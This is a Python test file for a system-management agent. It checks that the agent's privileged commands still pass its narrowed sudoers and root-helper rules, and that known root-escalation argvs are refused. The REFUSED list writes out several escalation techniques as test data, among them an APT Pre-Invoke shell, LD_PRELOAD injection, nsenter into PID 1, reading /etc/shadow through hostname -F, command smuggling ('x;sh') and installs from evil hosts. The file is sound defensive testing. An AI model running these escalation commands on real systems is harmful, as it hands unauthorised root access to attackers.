# Copyright (c) 2024-2026 Bryan Everly
# Licensed under the GNU Affero General Public License v3.0 (AGPL-3.0).
# See the LICENSE file in the project root for the full terms.

"""Every argv the agent builds for root is still allowed on its OS (ROADMAP
28.3).

tests/test_sudoers_escalations.py proves the sudoers files refuse the known
ways to become root.  This proves the other half: narrowing them broke no
feature.  The argvs come from the agent's own code (tests/agent_elevated_argvs
reads every privileged call site in src/), and each goes where the agent
sends it -- ``elevate`` decides: a sudoers rule of that OS's package
(tests/sudoers_policy reads them as sudo does), or the root helper's ``run``
verb, whose shapes (installer/common/agent-helper-run RUN_SHAPES) must take
it.  A word the code computes is filled from SAMPLES, keyed by the call
site's file and literal words, with real values; a call site only one OS or
package family reaches is named in ONLY.  The builders that make argvs from
data (service control, release upgrades) are run here as well.
"""

# pylint: disable=redefined-outer-name

import os
import re
import shlex
from typing import Dict, List, Optional, Sequence, Tuple

import pytest

from src.sysmanage_agent.core import agent_privileges
from tests import sudoers_policy
from tests.agent_elevated_argvs import Site, Slot, sites
from tests import agent_run_policy
from tests.agent_run_policy import FAMILIES, refusal

pytestmark = pytest.mark.skipif(os.name == "nt", reason="the helper is POSIX only")

# A call's own name for its OS (agent_self_upgrade uses lowercase names).
_SYSTEMS = {"linux": "Linux", "freebsd": "FreeBSD", "netbsd": "NetBSD",
            "openbsd": "OpenBSD"}  # fmt: skip
_HELPER = "/usr/sbin/sysmanage-agent-helper"
_KEY = "/var/run/sysmanage-agent/backup-keys/0f1e2d3c-4b5a-6978-8796-a5b4c3d2e1f0-0.key"
_EQUIP = "/var/lib/sysmanage-agent/equip/"
_AUR = "/tmp/sysmanage-upgrade-k2j4/sysmanage-agent/sysmanage-agent-3.18.0.1-1-x86_64.pkg.tar.zst"


def _key(path: str, *words: str) -> Tuple[str, str]:
    return path, " ".join(words)


# Real values for the words a call site computes: (file, its literal words
# with <?> / <*> for the computed ones) -> the argvs it builds.
SAMPLES: Dict[Tuple[str, str], List[List[str]]] = {
    # resync_clock's one chronyd directive (the helper's run allows exactly it).
    _key("src/sysmanage_agent/operations/clock_resync.py", "chronyd", "-q", "<?>"): [
        ["chronyd", "-q", "server pool.ntp.org iburst"],
        ["chronyd", "-q", "server 192.0.2.7 iburst"],
    ],
    _key("src/sysmanage_agent/backup/key_files.py", "tee", "<?>"): [["tee", _KEY]],
    _key("src/sysmanage_agent/backup/proxy_mixin.py", "systemctl", "<?>", "<?>"): [
        ["systemctl", "start", "restate-proxy.service"],
        ["systemctl", "restart", "restate-proxy.service"],
    ],
    _key("src/sysmanage_agent/backup/proxy_mixin.py", "sysrc", "<*>"): [
        ["sysrc", "restate_proxy_user=sysmanage-agent", "restate_proxy_umask=007"],
    ],
    _key("src/sysmanage_agent/backup/proxy_mixin.py", "service", "<?>", "<?>"): [
        ["service", "restate_proxy", "start"],
        ["service", "restate_proxy", "restart"],
    ],
    _key(
        "src/sysmanage_agent/collection/linux_update_applicators.py",
        "dnf",
        "system-upgrade",
        "download",
        "<?>",
        "-y",
    ): [["dnf", "system-upgrade", "download", "--releasever=44", "-y"]],
    # fwupd's device id is a SHA-1 (the helper's run takes nothing else, 28.3).
    _key(
        "src/sysmanage_agent/collection/linux_update_applicators.py",
        "fwupdmgr",
        "update",
        "<?>",
        "--assume-yes",
    ): [
        [
            "fwupdmgr",
            "update",
            "b6b5b8b3c0a2d1e4f5a6b7c8d9e0f1a2b3c4d5e6",
            "--assume-yes",
        ]
    ],
    _key(
        "src/sysmanage_agent/collection/update_detection_freebsd_base.py",
        "freebsd-update",
        "<*>",
    ): [
        ["freebsd-update", "--not-running-from-cron", "fetch"],
        ["freebsd-update", "--not-running-from-cron", "install"],
        ["freebsd-update", "updatesready"],
    ],
    _key("src/sysmanage_agent/collection/update_detection_pkgin.py", "pkgin", "<*>"): [
        ["pkgin", "update"],
        ["pkgin", "-n", "upgrade"],
        ["pkgin", "-y", "install", "curl-8.11.1", "nginx"],
    ],
    _key(
        "src/sysmanage_agent/operations/agent_self_upgrade.py",
        "/usr/bin/pacman",
        "-U",
        "--noconfirm",
        "<?>",
    ): [["/usr/bin/pacman", "-U", "--noconfirm", _AUR]],
    _key("src/sysmanage_agent/operations/hostname_operations.py", "sysrc", "<?>"): [
        ["sysrc", "hostname=host1.example.com"],
    ],
    _key(
        "src/sysmanage_agent/operations/linux_repository_operations.py",
        "dnf",
        "copr",
        "enable",
        "-y",
        "--",
        "<?>",
    ): [["dnf", "copr", "enable", "-y", "--", "bceverly/restate"]],
    _key(
        "src/sysmanage_agent/operations/linux_repository_operations.py",
        "dnf",
        "copr",
        "remove",
        "-y",
        "--",
        "<?>",
    ): [["dnf", "copr", "remove", "-y", "--", "bceverly/restate"]],
    _key(
        "src/sysmanage_agent/operations/linux_repository_operations.py",
        "zypper",
        "addrepo",
        "-f",
        "--",
        "<?>",
        "<?>",
    ): [
        [
            "zypper",
            "addrepo",
            "-f",
            "--",
            "https://download.opensuse.org/repositories/home:/x/openSUSE_Tumbleweed/",
            "home_x",
        ],
    ],
    _key("src/sysmanage_agent/operations/ubuntu_pro_operations.py", "pro", "<*>"): [
        ["pro", "enable", "--assume-yes", "esm-infra"],
        ["pro", "disable", "--assume-yes", "livepatch"],
        ["pro", "detach", "--assume-yes"],
        [
            "pro",
            "attach",
            "--no-auto-enable",
            "--attach-config",
            "/dev/shm/.sysmanage-pro-abc123.yaml",
        ],
    ],
}

# Call sites only some package families reach (the code checks the OS, or
# reaches sudo only where there is no root helper -- a root agent, which
# elevates nothing).  () = never through sudo.
ONLY: Dict[Tuple[str, str], Tuple[str, ...]] = {
    _key("src/sysmanage_agent/backup/key_files.py", "tee", "<?>"): (
        "freebsd",
        "netbsd",
    ),
    _key("src/sysmanage_agent/backup/proxy_mixin.py", "sysrc", "<*>"): ("freebsd",),
    _key("src/sysmanage_agent/backup/proxy_mixin.py", "service", "<?>", "<?>"): (
        "freebsd",
    ),
    _key("src/sysmanage_agent/operations/hostname_operations.py", "sysrc", "<?>"): (
        "freebsd",
    ),
    _key(
        "src/sysmanage_agent/operations/hostname_operations.py", "tee", "/etc/hostname"
    ): (
        "debian",
        "rhel",
        "suse",
        "arch",
    ),
    _key(
        "src/sysmanage_agent/operations/hostname_operations.py", "tee", "/etc/myname"
    ): ("netbsd",),
    # snap install goes to the helper's snap_install op when unprivileged.
    _key(
        "src/sysmanage_agent/collection/update_detection_linux.py",
        "snap",
        "install",
        "<?>",
    ): (),
    _key(
        "src/sysmanage_agent/collection/update_detection_linux.py",
        "snap",
        "install",
        "--classic",
        "<?>",
    ): (),
    # The self-upgrade's package install: as root the argv runs as it is;
    # not root, the package goes to the helper's package_install with the
    # server's signed checksum (ROADMAP 28.3), never to sudo / doas.  FreeBSD
    # installs no file: pkg upgrade by name from the signed repository (28.6).
    _key(
        "src/sysmanage_agent/operations/agent_self_upgrade.py",
        "/usr/sbin/pkg_add",
        "<*>",  # "-D unsigned" only while the host lacks the signify key (28.6)
        "-r",
        "<?>",
    ): (),
    _key(
        "src/sysmanage_agent/operations/agent_self_upgrade.py",
        "/usr/sbin/pkg_add",
        "<*>",  # "-C <conf>" only when the host trusts the NetBSD certificate (28.6)
        "-u",
        "<?>",
    ): (),
    _key(
        "src/sysmanage_agent/operations/agent_self_upgrade.py",
        "/sbin/apk",
        "add",
        "<*>",  # "--allow-untrusted" only while the host lacks the key (28.6)
        "<?>",
    ): (),
    # OpenBSD's pkg_add -I -u (the update scan applies OpenBSD's updates).
    _key(
        "src/sysmanage_agent/collection/update_detection_openbsd_pkg.py",
        "/usr/sbin/pkg_add",
        "-I",
        "-u",
        "<*>",
    ): ("openbsd",),
    # LXD (Ubuntu's snap): its bridge's forwarding and ufw reload.
    _key(
        "src/sysmanage_agent/operations/lxd_firewall_helper.py",
        "sysctl",
        "-w",
        "net.ipv4.ip_forward=1",
    ): ("debian", "rhel", "suse", "arch"),
    _key("src/sysmanage_agent/operations/lxd_firewall_helper.py", "ufw", "reload"): (
        "debian",
    ),
}


@pytest.fixture(scope="module")
def run_part():
    """The helper's plan part, where ``run`` lives."""
    return agent_run_policy.run_part()


def _site_key(site: Site) -> Tuple[str, str]:
    return site.path, " ".join(
        repr(w) if isinstance(w, Slot) else w for w in site.words
    )


def _filled(site: Site) -> List[List[str]]:
    if _site_key(site) in SAMPLES:
        return SAMPLES[_site_key(site)]
    argv: List[str] = []
    for word in site.words:
        if isinstance(word, Slot):
            argv.extend(["name0", "name1"] if word.many else ["name0"])
        else:
            argv.append(word)
    return [argv]


def _systems(site: Site) -> Sequence[str]:
    if site.system is None:
        return tuple(FAMILIES)
    name = _SYSTEMS.get(site.system.lower())
    return (name,) if name else ()


def verdict(_part, argv: List[str], system: str, families=None) -> Optional[str]:
    """Why ``argv`` would be refused on this OS, or None when it runs."""
    return refusal(argv, system, families)


def _targets(site: Site):
    """(OS, the package families there that reach this call site) pairs."""
    families = ONLY.get(_site_key(site))
    for system in _systems(site) if families != () else ():
        mine = None
        if families is not None:
            mine = tuple(f for f in FAMILIES[system] if f in families)
            if not mine:
                continue
        yield system, mine


def test_every_privileged_argv_of_the_agent_runs_on_its_os(run_part):
    problems = [
        f"{site.where} {system} {argv}: {why}"
        for site in sites()
        for system, mine in _targets(site)
        for argv in _filled(site)
        for why in [verdict(run_part, argv, system, mine)]
        if why
    ]
    assert not problems, "\n".join(problems)


def test_samples_and_exceptions_name_live_call_sites():
    live = {_site_key(site) for site in sites()}
    stale = sorted(set(SAMPLES) - live) + sorted(set(ONLY) - live)
    assert not stale, f"no such call site any more: {stale}"


def test_the_collector_finds_the_call_sites():
    found = sites()
    assert len(found) > 100
    assert any(s.words[:2] == ("systemctl", "daemon-reload") for s in found)
    assert any(s.words[0] == "freebsd-update" for s in found)


# ------------------------------------------------- argvs built from data


@pytest.mark.parametrize("action", ["start", "stop", "restart", "enable", "disable"])
@pytest.mark.parametrize("unit", ["nginx", "clamav-daemon.service", "restate-job@a.b"])
def test_service_control_runs_through_the_helper(run_part, monkeypatch, action, unit):
    # pylint: disable-next=import-outside-toplevel
    from src.sysmanage_agent.core import service_manager

    systemd = ("systemd", "/usr/bin/systemctl")
    monkeypatch.setattr(service_manager, "detect_manager", lambda: systemd)
    argv = service_manager.build_control_cmd(action, unit)
    assert verdict(run_part, argv, "Linux") is None, argv


@pytest.mark.parametrize(
    "unit",
    [
        "restate-job@0f1e2d3c.capture.service",
        "restate-proxy.service",
        "systemd-timesyncd",
    ],
)
def test_the_agents_own_units_run_through_the_helper(run_part, unit):
    for argv in (
        ["systemctl", "--no-block", "start", unit],
        ["systemctl", "reload", unit],
        ["/usr/bin/systemctl", "restart", unit],
        ["systemctl", "enable", unit],
    ):
        assert verdict(run_part, argv, "Linux") is None, argv


@pytest.mark.parametrize("action", ["start", "stop", "restart", "enable", "disable"])
@pytest.mark.parametrize("system", ["FreeBSD", "NetBSD"])
def test_bsd_service_control_is_allowed(run_part, action, system):
    # pylint: disable-next=import-outside-toplevel
    from src.sysmanage_agent.core import bsd_service_control

    argv = bsd_service_control.build_command(system, action, "nginx")
    if argv is not None:
        assert verdict(run_part, argv, system) is None, argv


@pytest.mark.parametrize("system", ["Linux", "FreeBSD", "NetBSD", "OpenBSD"])
@pytest.mark.parametrize("path", ["/etc/shadow", "/var/db/x y", "/root/.ssh/a-b.key"])
def test_the_restore_drills_digest_runs_on_its_os(run_part, system, path):
    """drill_probe's argv comes from core/sha256_tool (no literal here): the
    base sha256 on NetBSD and OpenBSD (28.3, 2026-12-22)."""
    # pylint: disable-next=import-outside-toplevel
    from src.sysmanage_agent.core.sha256_tool import sha256_argv

    argv, _parse = sha256_argv(path, system)
    assert agent_privileges.needs_elevation(argv, system) or agent_privileges.is_root()
    assert verdict(run_part, argv, system) is None, argv


_ESCALATOR = re.compile(r"(?:^|[;&|(]\s*|\s)sudo -n (.+?)(?=\s*(?:&&|\|\||;|\)|$))")


def _shell_argvs(command: str) -> List[List[str]]:
    """The argvs a shell command line runs through ``sudo -n``."""
    return [shlex.split(m.group(1)) for m in _ESCALATOR.finditer(command)]


def _release_commands(monkeypatch) -> Dict[str, List[str]]:
    # pylint: disable=import-outside-toplevel,protected-access
    from src.sysmanage_agent.operations import release_upgrade as ru
    from src.sysmanage_agent.operations import release_upgrade_platforms as rup

    monkeypatch.setattr(agent_privileges, "is_root", lambda: False)
    monkeypatch.setattr(agent_privileges, "_sudo_installed", lambda: True)
    from src.sysmanage_agent.core import root_helper

    monkeypatch.setattr(root_helper, "find_helper", lambda exists=None: _HELPER)
    monkeypatch.setattr(
        rup, "freebsd_conf_path", lambda: "/var/db/sysmanage-agent/fu.conf"
    )
    out = {}
    for method in (ru.UBUNTU, ru.TUMBLEWEED, ru.SLES):
        monkeypatch.setattr(agent_privileges, "_host_system", lambda: "Linux")
        out[method] = [ru._static_command(method)]
    for method, version in ((ru.FEDORA, "44"), (ru.LEAP, "16.0")):
        out[method] = [ru._versioned_command(method, version, {})[0]]
    out["leapp"] = [
        rup.leapp_command({"id": "rocky"}, "9.6"),
        rup.leapp_command({"id": "almalinux"}, "9"),
    ]
    monkeypatch.setattr(agent_privileges, "_host_system", lambda: "FreeBSD")
    out[ru.FREEBSD] = [ru._freebsd("14.3")]
    monkeypatch.setattr(agent_privileges, "_host_system", lambda: "NetBSD")
    monkeypatch.setattr(ru.platform, "machine", lambda: "amd64")
    out[ru.NETBSD] = [ru._netbsd("10.1")]
    return out


def test_release_upgrades_run_on_their_os(run_part, monkeypatch):
    systems = {"freebsd-update": "FreeBSD", "netbsd-sysupgrade": "NetBSD"}
    problems = []
    for method, commands in _release_commands(monkeypatch).items():
        system = systems.get(method, "Linux")
        for command in commands:
            argvs = _shell_argvs(command)
            assert argvs, (method, command)
            for argv in argvs:
                if argv[:2] == [_HELPER, "run"]:
                    argv = argv[3:]
                why = verdict(run_part, argv, system)
                if why:
                    problems.append(f"{method}: {argv}: {why}")
    assert not problems, "\n".join(problems)


# What the Pro+ engines' shell scripts run with ``sudo -n`` themselves (they
# cannot reach the helper): copied from module-source (virtualization_engine
# kvm_network.pxi, container_engine container_plans_lxd.pxi, observability
# graylog_shim.pxi and otel_multiplatform.pxi), as the files grant them.
ENGINE_SHELL_FORMS = {
    "debian": [
        "apt-get update",
        "apt-get install -y snapd",
        "apt-get install -f -y",
        "apt-get install -y qemu-system-x86 qemu-utils libvirt-daemon-system "
        + "libvirt-clients bridge-utils virtinst xorriso nftables",
        "apt-get install -y qemu-system-arm qemu-efi-aarch64 qemu-utils "
        + "libvirt-daemon-system libvirt-clients bridge-utils virtinst xorriso nftables",
    ],
    "rhel": [
        "dnf install -y snapd",
        "dnf makecache",
        "dnf install -y qemu-kvm libvirt libvirt-daemon-kvm virt-install bridge-utils "
        + "xorriso nftables",
        "dnf install -y qemu-kvm libvirt virt-install bridge-utils xorriso nftables",
        "dnf install -y qemu-kvm libvirt virt-install bridge-utils xorriso",
        "ln -s /var/lib/snapd/snap /snap",
    ],
    "suse": [
        "zypper refresh",
        "zypper install -y qemu-kvm libvirt libvirt-client virt-install bridge-utils "
        + "xorriso nftables",
    ],
}
_ENGINE_SYSTEMCTL = [
    "systemctl restart rsyslog",
    "systemctl restart syslog-ng",
    "systemctl enable --now snapd.socket",
    "systemctl enable libvirtd",
    "systemctl enable libvirtd.service",
    "systemctl start libvirtd",
    "systemctl is-active --quiet libvirtd",
    "systemctl daemon-reload",
]


@pytest.mark.parametrize("family", ["debian", "rhel", "suse", "arch"])
def test_the_engines_shell_forms_are_granted_exactly(family):
    forms = ENGINE_SHELL_FORMS.get(family, []) + _ENGINE_SYSTEMCTL
    refused = [f for f in forms if not sudoers_policy.sudo_allows(family, f.split())]
    assert not refused, refused
    # ...and nothing more: one more package, or an option, is refused.
    for form in ENGINE_SHELL_FORMS.get(family, []):
        words = form.split()
        if words[0] in ("apt-get", "dnf", "zypper"):
            assert not sudoers_policy.sudo_allows(family, words + ["evil"]), form
            assert not sudoers_policy.sudo_allows(
                family, [words[0], "-o", "x=y", *words[1:]]
            ), form


# The same check says no to the ways these grants used to reach root.
REFUSED = [
    ("Linux", ["apt-get", "-o", "APT::Update::Pre-Invoke::=/bin/sh", "update"]),
    ("Linux", ["apt", "changelog", "bash"]),
    ("Linux", ["apt-get", "install", "-y", "./evil.deb"]),
    ("Linux", ["dnf", "--setopt=pluginpath=/tmp", "install", "-y", "x"]),
    ("Linux", ["dnf", "install", "-y", "/tmp/evil.rpm"]),
    ("Linux", ["zypper", "--root", "/tmp/r", "install", "-y", "x"]),
    ("Linux", ["zypper", "--plus-repo", "http://evil/", "install", "-y", "x"]),
    ("Linux", ["pacman", "--hookdir", "/tmp/h", "-S", "--noconfirm", "x"]),
    ("Linux", ["pacman", "-U", "--noconfirm", "/tmp/evil.pkg.tar.zst"]),
    ("Linux", ["systemctl", "enable", "/tmp/evil.service"]),
    ("Linux", ["systemctl", "start", "debug-shell"]),
    ("Linux", ["systemctl", "start", "debug-shell.service"]),
    ("Linux", ["systemctl", "start", "emergency.target"]),
    ("Linux", ["systemctl", "set-environment", "LD_PRELOAD=/tmp/x.so"]),
    ("Linux", ["systemctl", "edit", "sshd"]),
    ("Linux", ["groupadd", "-o", "-g", "6", "disk2"]),
    ("Linux", ["groupadd", "-g", "6", "-p", "x", "disk2"]),
    ("Linux", ["hostname", "-F", "/etc/shadow"]),
    ("Linux", ["leapp", "upgrade", "--iso", "/tmp/x.iso"]),
    ("Linux", ["nsenter", "--mount=/proc/1/ns/mnt", "--", "systemctl", "start", "x"]),
    ("Linux", ["nsenter", "--target", "1", "--", "apt-get", "update"]),
    ("Linux", ["apt-get", "install", "-y", "a b"]),
    ("FreeBSD", ["freebsd-update", "-d", "/tmp", "--not-running-from-cron", "fetch"]),
    ("FreeBSD", ["freebsd-update", "--not-running-from-cron", "-r", "x;sh", "upgrade"]),
    ("FreeBSD", ["sysrc", "cron_program=/tmp/x"]),
    ("FreeBSD", ["service", "-E", "LD_PRELOAD=/tmp/x.so", "sshd", "restart"]),
    ("FreeBSD", ["pw", "groupadd", "g", "-g", "0", "-o"]),
    ("FreeBSD", ["hostname", "-F", "/etc/master.passwd"]),
    ("NetBSD", ["pkgin", "-c", "/tmp/chroot", "-y", "install", "x"]),
    ("NetBSD", ["groupadd", "-o", "-g", "0", "g0"]),
    ("NetBSD", ["sysupgrade", "-o", "RELEASEDIR=/tmp/x", "auto", "https://evil/"]),
    # A package FILE goes only to package_install, with the server's signed
    # checksum (ROADMAP 28.3, decision 2026-12-18): never through run / sudo.
    (
        "Linux",
        ["apt-get", "install", "-y", _EQUIP + "restate-5.4.0.1-debian13-amd64.deb"],
    ),
    ("Linux", ["dnf", "install", "-y", _EQUIP + "restate-5.4.0.1-1.el9.x86_64.rpm"]),
    (
        "Linux",
        [
            "zypper",
            "--non-interactive",
            "install",
            "--allow-unsigned-rpm",
            _EQUIP + "restate-5.4.0.1-1.opensuseleap16.0.x86_64.rpm",
        ],
    ),
    ("Linux", ["apk", "add", "--allow-untrusted", "/tmp/evil.apk"]),
    ("Linux", ["apk", "add", "--repository", "http://evil/", "x"]),
    ("Linux", ["apk", "--root", "/tmp/r", "add", "x"]),
    ("FreeBSD", ["pkg", "install", "-y", "/tmp/evil.pkg"]),
    ("FreeBSD", ["pkg", "install", "-y", "./evil.pkg"]),
    (
        "FreeBSD",
        ["pkg", "add", "-f", "/var/db/sysmanage-agent/equip/restate-5.4.0.1.pkg"],
    ),
    ("FreeBSD", ["pkg", "-o", "PKG_DBDIR=/tmp/x", "install", "-y", "x"]),
    ("FreeBSD", ["pkg", "-c", "/tmp/chroot", "install", "-y", "x"]),
    ("NetBSD", ["pkg_add", "/tmp/evil.tgz"]),
    ("NetBSD", ["pkg_add", "-U", "/var/db/sysmanage-agent/equip/restate-5.4.0.1.tgz"]),
    ("NetBSD", ["pkg_add", "-K", "/tmp/db", "x"]),
    ("OpenBSD", ["pkg_add", "-D", "unsigned", "/tmp/evil.tgz"]),
    ("OpenBSD", ["pkg_add", "/tmp/evil.tgz"]),
    ("OpenBSD", ["pkg_add", "-B", "/tmp/root", "x"]),
    ("OpenBSD", ["rcctl", "set", "sshd", "flags", "-o", "ForceCommand=/tmp/x"]),
    ("OpenBSD", ["sysupgrade", "https://evil.example/pub/OpenBSD/"]),
    ("OpenBSD", ["sysupgrade", "-b", "/tmp/base"]),
    ("OpenBSD", ["groupadd", "-o", "-g", "0", "wheel2"]),
    ("OpenBSD", ["hostname", "-F", "/etc/master.passwd"]),
    ("OpenBSD", ["kill", "-s", "KILL", "-1"]),
    ("OpenBSD", ["pfctl", "-f", "/tmp/evil.conf"]),
]


@pytest.mark.parametrize("system, argv", REFUSED)
def test_the_old_ways_to_root_are_refused(run_part, system, argv):
    assert verdict(run_part, argv, system) is not None, argv
